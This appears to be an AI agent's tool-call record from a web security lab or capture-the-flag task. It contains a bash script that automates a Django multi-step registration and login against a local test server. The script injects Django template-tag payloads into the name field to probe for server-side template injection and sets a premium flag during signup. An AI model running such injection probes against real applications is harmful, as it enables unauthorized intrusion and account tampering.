# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"cat \u003e /tmp/regN.sh \u003c\u003c 'SCRIPT'\n#!/bin/bash\nB=http://127.0.0.1:32823\nrun(){\n  N=\"$1\"; TAG=$2\n  J=/tmp/n_$TAG.txt; rm -f $J\n  tok(){ grep -o 'csrfmiddlewaretoken\" value=\"[^\"]*' \"$2\" | cut -d'\"' -f3; }\n  curl -s -c $J $B/accounts/register/step1/ -o /tmp/n1.html; P=$(tok x /tmp/n1.html)\n  curl -s -b $J -c $J -e \"$B/accounts/register/step1/\" --data-urlencode \"csrfmiddlewaretoken=$P\" --data-urlencode \"name=$N\" --data-urlencode 'password=SuperSecurePass123' $B/accounts/register/step1/ -o /dev/null -w \"s1:%{http_code} \"\n  curl -s -b $J -c $J -e \"$B/accounts/register/step1/\" $B/accounts/register/step2/ -o /tmp/n2.html; P2=$(tok x /tmp/n2.html)\n  curl -s -b $J -c $J -e \"$B/accounts/register/step2/\" --data-urlencode \"csrfmiddlewaretoken=$P2\" --data-urlencode \"email=nn$TAG@test.local\" $B/accounts/register/step2/ -o /dev/null -w \"s2:%{http_code} \"\n  curl -s -b $J -c $J -e \"$B/accounts/register/step2/\" $B/accounts/register/step3/ -o /tmp/n3.html; P3=$(tok x /tmp/n3.html)\n  S=$(curl -s -b $J -c $J -e \"$B/accounts/register/step3/\" --data-urlencode \"csrfmiddlewaretoken=$P3\" --data-urlencode 'is_premium=on' -o /tmp/n3o.html -w '%{http_code}' $B/accounts/register/step3/)\n  echo \"[$N] s3=$S\"\n  if [ \"$S\" = \"200\" ]; then\n    curl -s -b $J -c $J -e \"$B/accounts/login/\" $B/accounts/login/ -o /tmp/n4.html; PL=$(tok x /tmp/n4.html)\n    L=$(curl -s -b $J -c $J -e \"$B/accounts/login/\" --data-urlencode \"csrfmiddlewaretoken=$PL\" --data-urlencode \"username=nn$TAG@test.local\" --data-urlencode 'password=SuperSecurePass123' -o /dev/null -w '%{http_code}' $B/accounts/login/)\n    if [ \"$L\" = \"302\" ]; then\n      curl -s -b $J -c $J -L $B/accounts/home/ -o /tmp/nh_$TAG.html\n      grep -o 'Welcome, [^\u003c]*' /tmp/nh_$TAG.html | head -1\n    else echo \"login $L\"; fi\n  fi\n}\nrun '{% now \"j\" %}' p1\nrun \"{{ ''|default:'ZQXV' }}\" p2\nrun '{{ csrf_token }}' p3\nexit 0\nSCRIPT\nbash /tmp/regN.sh"},"identifier":"now_tag_decisive"}
```

